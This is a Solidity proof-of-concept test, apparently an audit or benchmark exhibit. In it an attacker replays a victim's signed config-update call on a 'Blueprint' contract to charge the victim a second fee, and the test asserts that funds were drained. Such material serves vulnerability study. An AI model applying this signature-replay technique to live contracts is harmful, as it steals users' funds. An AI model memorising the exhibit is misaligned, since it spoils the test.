// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L09_r1 is ExhibitHarness {
    address constant ALICE = address(0xBEEF);
    address constant BOB = address(0xBAD);

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1 ether);

        mockToken.mint(ALICE, 100 ether);
        vm.startPrank(ALICE);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _aliceCreatesAgent() internal returns (bytes32 reqId) {
        vm.startPrank(ALICE);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "http://x", address(mockToken)
        );
        vm.stopPrank();
        // worker picks up the deployment so status != Issued
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        bytes32 reqId = _aliceCreatesAgent();

        _victim(ALICE);
        _attacker(BOB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Alice signs an update-config authorization
        string memory cfg = "updatedConfig";
        (bytes memory sig, address aliceSigner) = generateSignature(projectId, cfg, "app.crestal.network");
        assertEq(aliceSigner, ALICE, "signer mismatch");

        // Alice's own legitimate call (fee #1)
        vm.prank(ALICE);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, cfg, sig);
        uint256 balAfterFirst = mockToken.balanceOf(ALICE);

        // Bob replays the exact same calldata (fee #2)
        bytes memory data = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfigWithSig,
            (address(mockToken), projectId, reqId, cfg, sig)
        );
        bool ok = _bypass("replayUpdateConfigSig", address(blueprint), data);
        assertTrue(ok, "replay of victim signature failed");

        // Alice charged twice: replay drained another fee from her
        assertEq(
            mockToken.balanceOf(ALICE),
            balAfterFirst - 1 ether,
            "victim was not charged again on replay"
        );
        assertLt(mockToken.balanceOf(ALICE), 98 ether, "victim funds not drained");
    }
}
